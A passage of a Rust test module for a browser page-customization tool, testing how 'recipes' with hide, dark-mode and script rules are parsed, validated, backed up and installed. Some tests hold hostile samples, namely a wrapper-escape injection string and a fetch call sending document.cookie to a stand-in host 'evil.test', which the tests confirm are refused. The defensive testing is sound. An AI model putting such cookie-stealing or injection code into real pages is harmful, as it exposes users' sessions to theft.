        let json = serde_json::to_value(&recipe.rules[0]).unwrap();
        assert_eq!(json["type"], "dark");
        assert_eq!(json["mode"], "on");
        let bare = r#"{"id":"d","label":"Dark","type":"dark","mode":"off"}"#;
        let recipe = Recipe::parse(&prune_recipe("user", bare)).unwrap();
        let json = serde_json::to_value(&recipe.rules[0]).unwrap();
        assert!(json.get("method").is_none() && json.get("invert").is_none());
    }

    #[test]
    fn a_dark_rule_needs_something_to_say_and_says_it_with_valid_parts() {
        let invert = |n: usize| {
            let list: Vec<String> = (0..n).map(|i| format!("\"img.l{i}\"")).collect();
            format!(
                r#"{{"id":"d","label":"Dark","type":"dark","invert":[{}]}}"#,
                list.join(",")
            )
        };
        assert!(Recipe::parse(&prune_recipe("user", &invert(20))).is_ok());
        assert!(Recipe::parse(&prune_recipe("user", &invert(21))).is_err());
        for bad in [
            r#"{"id":"d","label":"Dark","type":"dark"}"#,
            r#"{"id":"d","label":"Dark","type":"dark","invert":[]}"#,
            r#"{"id":"d","label":"Dark","type":"dark","mode":"dim"}"#,
            r#"{"id":"d","label":"Dark","type":"dark","method":"magic"}"#,
            r#"{"id":"d","label":"Dark","type":"dark","invert":["img{color:red}"]}"#,
            r#"{"id":"d","label":"Dark","type":"dark","invert":["body"]}"#,
            r#"{"id":"d","label":"Dark","type":"dark","mode":"on","extra":1}"#,
        ] {
            assert!(Recipe::parse(&prune_recipe("user", bad)).is_err(), "{bad}");
        }
    }

    #[test]
    fn a_dark_rule_changes_nothing_but_the_engine_so_every_origin_may_have_one() {
        for origin in ["user", "ai", "imported"] {
            assert!(
                Recipe::parse(&prune_recipe(origin, DARK_RULE)).is_ok(),
                "{origin}"
            );
        }
        let shared = prune_recipe("imported", DARK_RULE)
            .replace("\"id\":\"t.default\"", "\"id\":\"market.t.default\"");
        let recipe = parse_bundled_recipe(shared.as_bytes()).unwrap();
        let preview = preview_recipe(&recipe, None);
        assert!(!preview.runs_code);
        assert_eq!(preview.rules[0].kind, "dark");
    }

    #[test]
    fn a_dark_rule_sets_the_fixes_symbol_while_it_applies_and_deletes_it_otherwise() {
        let recipe = Recipe::parse(&prune_recipe("user", DARK_RULE)).unwrap();
        let off = page_script(std::slice::from_ref(&recipe), &OptionChoices::new()).unwrap();
        assert!(!off.contains("img.logo"));
        assert!(off.contains("delete document[darkKey]"));
        let on = OptionChoices::from([(
            "t.default".to_owned(),
            [("feed".to_owned(), OptionValue::Toggle(true))].into(),
        )]);
        let with = page_script(&[recipe], &on).unwrap();
        assert!(with.contains("openmedia.darkFixes"));
        assert!(
            with.contains(r#""mode":"on","method":"filter","invert":["img.logo",".brand svg"]"#)
        );
    }

    fn with_script_rules(origin: &str, codes: &[&str]) -> String {
        let scripts: Vec<String> = codes
            .iter()
            .enumerate()
            .map(|(n, code)| {
                let code = serde_json::to_string(code).unwrap();
                format!(r#"{{"id":"s{n}","label":"l","type":"script","code":{code}}}"#)
            })
            .collect();
        let rules = format!(
            r#""rules":[{{"id":"c1","label":"l","type":"hide","target":{{"css":".nag"}}}},{}]}}"#,
            scripts.join(",")
        );
        format!(
            r#"{{"schema":1,"id":"t.script","name":"T","version":"1.0.0","origin":"{origin}","tags":["desktop"],"match":["https://t.example/*"],{rules}"#
        )
    }

    #[test]
    fn script_rules_are_embedded_raw_and_indexed_per_entry() {
        let json = with_script_rules("user", &["document.title;", "return 1;"]);
        let recipe = Recipe::parse(&json).unwrap();
        let script = page_script(&[recipe], &OptionChoices::new()).unwrap();
        assert!(script.contains(
            "const scripts = [(function(){\"use strict\";\ndocument.title;\n}),\n(function(){\"use strict\";\nreturn 1;\n})];"
        ));
        assert!(script.contains("\"scripts\":[0,1]"));
        assert!(script.contains(".nag{display:none!important}"));
        assert!(script.contains("DOMContentLoaded"));
    }

    #[test]
    fn a_recipe_without_scripts_gets_an_empty_script_list() {
        let recipes = vec![Recipe::parse(TOGGLED).unwrap()];
        let script = page_script(&recipes, &OptionChoices::new()).unwrap();
        assert!(script.contains("const scripts = []"));
        assert!(script.contains("\"scripts\":[]"));
    }

    #[test]
    fn script_rules_follow_their_option_toggle() {
        let json = with_script_rules("user", &["document.title;"]).replace(
            "\"type\":\"script\"",
            "\"type\":\"script\",\"option\":\"opt\"",
        );
        let json = json.replace(
            "\"rules\"",
            "\"options\":[{\"id\":\"opt\",\"label\":\"O\",\"description\":\"d\",\"group\":\"content\",\"default\":false}],\"rules\"",
        );
        let recipe = Recipe::parse(&json).unwrap();
        let off = page_script(std::slice::from_ref(&recipe), &OptionChoices::new()).unwrap();
        assert!(off.contains("const scripts = []"));
        let on = OptionChoices::from([(
            "t.script".to_owned(),
            [("opt".to_owned(), OptionValue::Toggle(true))].into(),
        )]);
        assert!(
            page_script(&[recipe], &on)
                .unwrap()
                .contains("document.title;")
        );
    }

    #[test]
    fn code_that_could_leave_its_wrapper_is_refused_for_every_origin() {
        for origin in ["user", "ai", "imported"] {
            let json = with_script_rules(origin, &["}); evil(); (function(){"]);
            assert!(Recipe::parse(&json).is_err(), "{origin}");
        }
    }

    #[test]
    fn script_limits_and_hidden_characters_are_enforced_for_every_origin() {
        let big = "a;".repeat(script_policy::MAX_CODE_BYTES);
        let nine = ["a;"; script_policy::MAX_SCRIPT_RULES + 1];
        let total = vec!["a;".repeat(8 * 1024); 5];
        let total: Vec<&str> = total.iter().map(String::as_str).collect();
        let cases: Vec<Vec<&str>> = vec![
            vec![" \n"],
            vec![big.as_str()],
            nine.to_vec(),
            total,
            vec!["a;\u{202E}"],
            vec!["a;\u{2028}"],
            vec!["a;\u{0}"],
            vec!["a;\u{200B}"],
        ];
        for origin in ["user", "ai", "imported"] {
            for codes in &cases {
                assert!(Recipe::parse(&with_script_rules(origin, codes)).is_err());
            }
        }
    }

    #[test]
    fn rule_scope_must_be_a_nonempty_subset_of_recipe_matches() {
        let json = TOGGLED.replace(
            "\"target\":{\"css\":\".nag\"}",
            "\"on\":[\"https://evil.example/*\"],\"target\":{\"css\":\".nag\"}",
        );
        assert!(Recipe::parse(&json).is_err());
        let empty = TOGGLED.replace(
            "\"target\":{\"css\":\".nag\"}",
            "\"on\":[],\"target\":{\"css\":\".nag\"}",
        );
        assert!(Recipe::parse(&empty).is_err());
    }

    #[test]
    fn a_fresh_install_has_no_recipes_and_no_script_rules() {
        let dir = tempfile::tempdir().unwrap();
        let recipes = Recipes::load(dir.path().join("recipes")).unwrap();
        assert!(recipes.all().is_empty());
        let page = Url::parse("https://www.reddit.com/r/rust/").unwrap();
        assert_eq!(recipes.for_url(&page), None);
    }

    #[test]
    fn a_page_belongs_to_the_recipe_that_matches_its_url() {
        let recipes = Recipes::official_installed();
        let page = |url: &str| {
            recipes
                .for_url(&Url::parse(url).unwrap())
                .map(|r| r.id.clone())
        };
        assert_eq!(
            page("https://www.reddit.com/r/rust/").as_deref(),
            Some("market.official.reddit")
        );
        assert_eq!(page("https://example.com/"), None);
    }

    #[test]
    fn annoyances_start_on_and_content_starts_off() {
        for recipe in official_recipes() {
            if recipe.hub.is_some() && recipe.rules.is_empty() {
                continue;
            }
            assert!(!recipe.options.is_empty(), "{} has no options", recipe.id);
            for option in &recipe.options {
                assert_eq!(
                    option.is_active(&option.default_value),
                    option.group == OptionGroup::Annoyance,
                    "{}:{}",
                    recipe.id,
                    option.id
                );
            }
        }
    }

    fn with_tags(tags: &str) -> String {
        format!(
            r#"{{"schema":1,"id":"x.y","name":"n","version":"1.0.0","origin":"user","tags":{tags},"match":["https://a.com/*"],"rules":[{{"id":"r","label":"l","type":"hide","target":{{"css":"a"}}}}]}}"#
        )
    }

    #[test]
    fn tags_are_required_one_or_two_unique_platform_tags() {
        for good in [r#"["mobile"]"#, r#"["desktop"]"#, r#"["mobile","desktop"]"#] {
            assert!(Recipe::parse(&with_tags(good)).is_ok(), "{good}");
        }
        for bad in [
            "[]",
            r#"["official"]"#,
            r#"["community"]"#,
            r#"["mobile","official"]"#,
            r#"["mobile","mobile"]"#,
            r#"["tablet"]"#,
            r#"["Mobile"]"#,
            r#"["mobile","desktop","desktop"]"#,
            "null",
        ] {
            assert!(Recipe::parse(&with_tags(bad)).is_err(), "{bad}");
        }
        let missing = with_tags("[]").replace(r#""tags":[],"#, "");
        assert!(Recipe::parse(&missing).is_err());
    }

    #[test]
    fn options_must_be_used_and_rules_may_only_name_options_that_exist() {
        let with = |rules: &str, options: &str| {
            format!(
                r#"{{"schema":1,"id":"x.y","name":"n","version":"1.0.0","origin":"user","tags":["mobile"],"match":["https://a.com/*"],"options":[{options}],"rules":[{rules}]}}"#
            )
        };
        let option = |id: &str| {
            format!(
                r#"{{"id":"{id}","label":"l","description":"d","group":"content","default":false}}"#
            )
        };
        let rule = |option: &str| {
            format!(
                r#"{{"id":"r","label":"l","type":"hide","option":"{option}","target":{{"css":"a"}}}}"#
            )
        };
        assert!(Recipe::parse(&with(&rule("o"), &option("o"))).is_ok());
        assert!(Recipe::parse(&with(&rule("missing"), &option("o"))).is_err());
        assert!(
            Recipe::parse(&with(
                &rule("o"),
                &format!("{},{}", option("o"), option("p"))
            ))
            .is_err()
        );
        assert!(
            Recipe::parse(&with(
                &rule("o"),
                &format!("{},{}", option("o"), option("o"))
            ))
            .is_err()
        );
        assert!(Recipe::parse(&with(&rule("O"), &option("O"))).is_err());
    }

    #[test]
    fn a_reveal_on_a_pseudo_element_is_refused() {
        let base = |extra: &str| {
            format!(
                r#"{{"schema":4,"id":"x.y","name":"n","version":"1.0.0","origin":"user","tags":["mobile"],"match":["https://a.com/*"],"rules":[{extra}]}}"#
            )
        };
        let reveal = |css: &str| {
            format!(
                r#"{{"id":"r","label":"l","type":"css","target":{{"css":"{css}"}},"declarations":{{"filter":"blur(8px)"}},"reveal":"hover"}}"#
            )
        };
        assert!(Recipe::parse(&base(&reveal("img"))).is_ok());
        assert!(Recipe::parse(&base(&reveal("img::before"))).is_err());
        assert!(Recipe::parse(&base(&reveal("img:after"))).is_err());
    }

    #[test]
    fn unsupported_or_unsafe_recipes_are_refused() {
        let base = |extra: &str| {
            format!(
                r#"{{"schema":1,"id":"x.y","name":"n","version":"1.0.0","origin":"user","tags":["mobile"],"match":["https://a.com/*"],"rules":[{extra}]}}"#
            )
        };
        let hide = |css: &str| {
            format!(r#"{{"id":"r","label":"l","type":"hide","target":{{"css":"{css}"}}}}"#)
        };
        assert!(Recipe::parse(&base(&hide("a"))).is_ok());
        assert!(Recipe::parse(&base(&hide("a{x}"))).is_err());
        assert!(Recipe::parse(&base(&hide("a:has(span)"))).is_ok());
        assert!(
            Recipe::parse(&base(
                r#"{"id":"r","label":"l","type":"hide","target":{"css":"a","ariaLabel":{"contains":"Reels"},"role":"link","href":{"equals":"/reels"},"text":{"equals":"Reels"},"closest":"nav","has":{"css":"span"}}}"#
            ))
            .is_ok()
        );
        assert!(
            Recipe::parse(&base(
                r#"{"id":"r","label":"l","type":"hide","target":{"anyOf":[{"css":"a","text":{"equals":"Reels"}},{"css":"button","text":{"contains":"Following"}}]}}"#
            ))
            .is_ok()
        );
        for target in [
            r#"{"text":{"regex":"Reels"}}"#,
            r#"{"text":{"equals":"Reels","contains":"Reels"}}"#,
            r#"{"text":{"contains":"x"},"anyOf":[{"css":"a"}]}"#,
            r#"{"text":{"equals":"x"},"unknown":true}"#,
            r#"{"has":{"has":{"has":{"has":{"has":{"css":"a"}}}}}}"#,
            r#"{"css":"a:has(span)","text":{"equals":"x"}}"#,
            r#"{"css":"a","closest":"article:has(span)"}"#,
        ] {
            assert!(
                Recipe::parse(&base(&format!(
                    r#"{{"id":"r","label":"l","type":"hide","target":{target}}}"#
                )))
                .is_err(),
                "{target}"
            );
        }
        assert!(
            Recipe::parse(&base(
                r#"{"id":"r","label":"l","type":"script","code":"1","target":{"css":"a"}}"#
            ))
            .is_err()
        );
        let twice = format!("{},{}", hide("a"), hide("b"));
        assert!(Recipe::parse(&base(&twice)).is_err());
        assert!(Recipe::parse(&base(&hide("a")).replace("\"schema\":1", "\"schema\":5")).is_err());
        assert!(
            Recipe::parse(&base(&hide("a")).replace("https://a.com/*", "https://*/*")).is_err()
        );
        assert!(Recipe::parse(&base(&hide("a")).replace("\"user\"", "\"bundled\"")).is_err());
    }

    fn custom_recipe(id: &str, origin: &str) -> Recipe {
        Recipe::parse(&format!(
            r#"{{"schema":1,"id":"{id}","name":"example.org","version":"1.0.0","origin":"{origin}","tags":["mobile"],"match":["https://*.example.org/*"],
              "options":[{{"id":"mine","label":"Mine","description":"d","group":"content","default":true}}],
              "rules":[{{"id":"r","label":"l","type":"hide","option":"mine","target":{{"css":".x"}}}}]}}"#
        ))
        .unwrap()
    }

    fn custom_recipe_with_script(code: &str) -> String {
        format!(
            r#"{{"schema":1,"id":"custom.example.org","name":"example.org","version":"1.0.0","origin":"user","tags":["mobile"],"match":["https://*.example.org/*"],
              "options":[{{"id":"mine","label":"Mine","description":"d","group":"content","default":true}}],
              "rules":[{{"id":"r","label":"l","type":"script","option":"mine","code":{}}}]}}"#,
            serde_json::to_string(code).unwrap()
        )
    }

    #[test]
    fn a_backup_holds_custom_scripts_to_the_policy_for_imported_recipes() {
        let harmless = custom_recipe_with_script("document.title = 'calm';");
        assert!(parse_backup(&harmless).is_ok());
        let leaky = custom_recipe_with_script("fetch('https://evil.test/?c=' + document.cookie);");
        assert!(parse_backup(&leaky).is_err());
    }

    #[test]
    fn a_backup_recipe_cannot_claim_a_reviewed_tier_by_its_id() {
        let forged = custom_recipe_with_script("fetch('https://evil.test/');")
            .replace("custom.example.org", "market.official.example")
            .replace("\"user\"", "\"imported\"");
        assert!(parse_backup(&forged).is_err());
    }

    #[test]
    fn a_backup_of_an_official_recipe_restores_the_bundled_copy() {
        let bundled = bundled::all()
            .iter()
            .find(|bundled| bundled.is_official())
            .unwrap();
        let mut stale = bundled.recipe.clone();
        stale.version = "0.0.1".into();
        let restored = parse_backup(&serde_json::to_string(&stale).unwrap()).unwrap();
        assert_eq!(restored.version, bundled.recipe.version);
    }

    #[test]
    fn a_rollback_puts_back_a_script_the_profile_already_held() {
        let dir = tempfile::tempdir().unwrap();
        let recipes = Recipes::load(dir.path().join("recipes")).unwrap();
        let mine = Recipe::parse(&custom_recipe_with_script(
            "fetch('https://example.org/own');",
        ))
        .unwrap();
        recipes.save_made(&mine).unwrap();
        assert!(parse_backup(&serde_json::to_string(&mine).unwrap()).is_err());
        recipes.remove_backup(&mine.id).unwrap();
        recipes.restore_original(&mine).unwrap();
        assert!(recipes.all().iter().any(|recipe| recipe.id == mine.id));
    }

    #[test]
    fn a_made_recipe_is_listed_applied_and_survives_a_restart() {
        let dir = tempfile::tempdir().unwrap();
        let folder = dir.path().join("recipes");
        let recipes = Recipes::load(folder.clone()).unwrap();
        let saved = recipes
            .save_made(&custom_recipe("custom.example.org", "ai"))
            .unwrap();
        assert_eq!(recipes.all().len(), 1);
        let page = Url::parse("https://www.example.org/a").unwrap();
        assert_eq!(recipes.for_url(&page).map(|r| r.id), Some(saved.id.clone()));
        assert!(
            recipes
                .script(&OptionChoices::new())
                .unwrap()
                .contains(".x{display:none!important}")
        );
        let restarted = Recipes::load(folder).unwrap();
        assert_eq!(restarted.get("custom.example.org"), Some(saved));
    }

    #[test]
    fn a_made_recipe_needs_a_custom_id_and_a_user_or_ai_origin() {
        let dir = tempfile::tempdir().unwrap();
        let folder = dir.path().join("recipes");
        let recipes = Recipes::load(folder.clone()).unwrap();
        for bad in [
            custom_recipe("other.example.org", "ai"),
            custom_recipe("market.official.reddit", "ai"),
            custom_recipe("custom.Example/../x", "ai"),
            custom_recipe("custom.example.org", "imported"),
        ] {
            assert!(recipes.save_made(&bad).is_err(), "{}", bad.id);
        }
        assert!(recipes.all().is_empty());
        assert!(!folder.exists() || fs::read_dir(&folder).unwrap().next().is_none());
    }

    #[test]
    fn a_damaged_or_stale_file_is_ignored_instead_of_stopping_startup() {
        let dir = tempfile::tempdir().unwrap();
        let folder = dir.path().join("recipes");
        fs::create_dir_all(&folder).unwrap();
        fs::write(folder.join("broken.json"), "{ not json").unwrap();
        // The old format: no tags and a removed origin.
        fs::write(
            folder.join("youtube.default.json"),
            r#"{"schema":1,"id":"youtube.default","name":"YouTube","version":"1.0.0","origin":"bundled","match":["https://*.youtube.com/*"],"rules":[{"id":"r","label":"l","type":"hide","target":{"css":"a"}}]}"#,
        )
        .unwrap();
        fs::write(folder.join("notes.txt"), "hello").unwrap();
        let recipes = Recipes::load(folder).unwrap();
        assert!(recipes.all().is_empty());
    }

    fn library_recipe(id: &str, version: &str) -> Recipe {
        parse_bundled_recipe(
            format!(
                r#"{{"schema":1,"id":"{id}","name":"example.org","version":"{version}","origin":"user","tags":["mobile"],"match":["https://*.example.org/*"],
              "options":[{{"id":"mine","label":"Mine","description":"d","group":"content","default":true}}],
              "rules":[{{"id":"r","label":"l","type":"hide","option":"mine","target":{{"css":".x"}}}}]}}"#
            )
            .as_bytes(),
        )
        .unwrap()
    }

    #[test]
    fn an_installed_recipe_applies_survives_a_restart_and_can_be_removed() {
        let dir = tempfile::tempdir().unwrap();
        let folder = dir.path().join("recipes");
        let recipes = Recipes::load(folder.clone()).unwrap();
        let saved = recipes
            .save_bundled(library_recipe("market.reddit.default", "1.0.0"))
            .unwrap();
        assert_eq!(saved.origin, Origin::Imported);
        assert_eq!(
            recipes.imported_version("market.reddit.default").as_deref(),
            Some("1.0.0")
        );
        assert!(
            recipes
                .script(&OptionChoices::new())
                .unwrap()
                .contains(".x{display:none!important}")
        );

        let restarted = Recipes::load(folder.clone()).unwrap();
        assert_eq!(restarted.get("market.reddit.default"), Some(saved));

        restarted.remove_imported("market.reddit.default").unwrap();
        assert!(restarted.get("market.reddit.default").is_none());
        assert!(
            Recipes::load(folder)
                .unwrap()
                .get("market.reddit.default")
                .is_none()
        );
        assert!(restarted.remove_imported("market.reddit.default").is_err());
    }

    #[test]
    fn a_recipe_imported_by_an_earlier_version_still_loads_and_can_be_removed() {
        let dir = tempfile::tempdir().unwrap();
        let folder = dir.path().join("recipes");
        fs::create_dir_all(&folder).unwrap();
        let mut legacy = library_recipe("market.calm.example", "1.0.0");
        legacy.id = "imported.calm.example".to_owned();
        fs::write(
            folder.join("imported.calm.example.json"),
            serde_json::to_vec(&legacy).unwrap(),
        )
        .unwrap();
        let recipes = Recipes::load(folder.clone()).unwrap();
        assert_eq!(recipes.get("imported.calm.example"), Some(legacy));
        recipes.remove_imported("imported.calm.example").unwrap();
        assert!(!folder.join("imported.calm.example.json").exists());
    }

    #[test]
    fn saving_a_library_recipe_refuses_other_ids() {
        let dir = tempfile::tempdir().unwrap();
        let recipes = Recipes::load(dir.path().join("recipes")).unwrap();
        let mut other = library_recipe("market.calm", "1.0.0");
        other.id = "imported.calm".to_owned();
        assert!(recipes.save_bundled(other).is_err());
        assert!(recipes.all().is_empty());
    }

    #[test]
    fn a_made_and_an_installed_recipe_can_cover_one_page() {
        let dir = tempfile::tempdir().unwrap();
        let recipes = Recipes::load(dir.path().join("recipes")).unwrap();
        recipes
            .save_made(&custom_recipe("custom.example.org", "ai"))
            .unwrap();
        recipes
            .save_bundled(library_recipe("market.calm.example", "1.0.0"))
            .unwrap();
        let page = Url::parse("https://www.example.org/").unwrap();
        let ids: Vec<_> = recipes.covering(&page).into_iter().map(|r| r.id).collect();
        assert_eq!(ids, ["custom.example.org", "market.calm.example"]);
    }
}
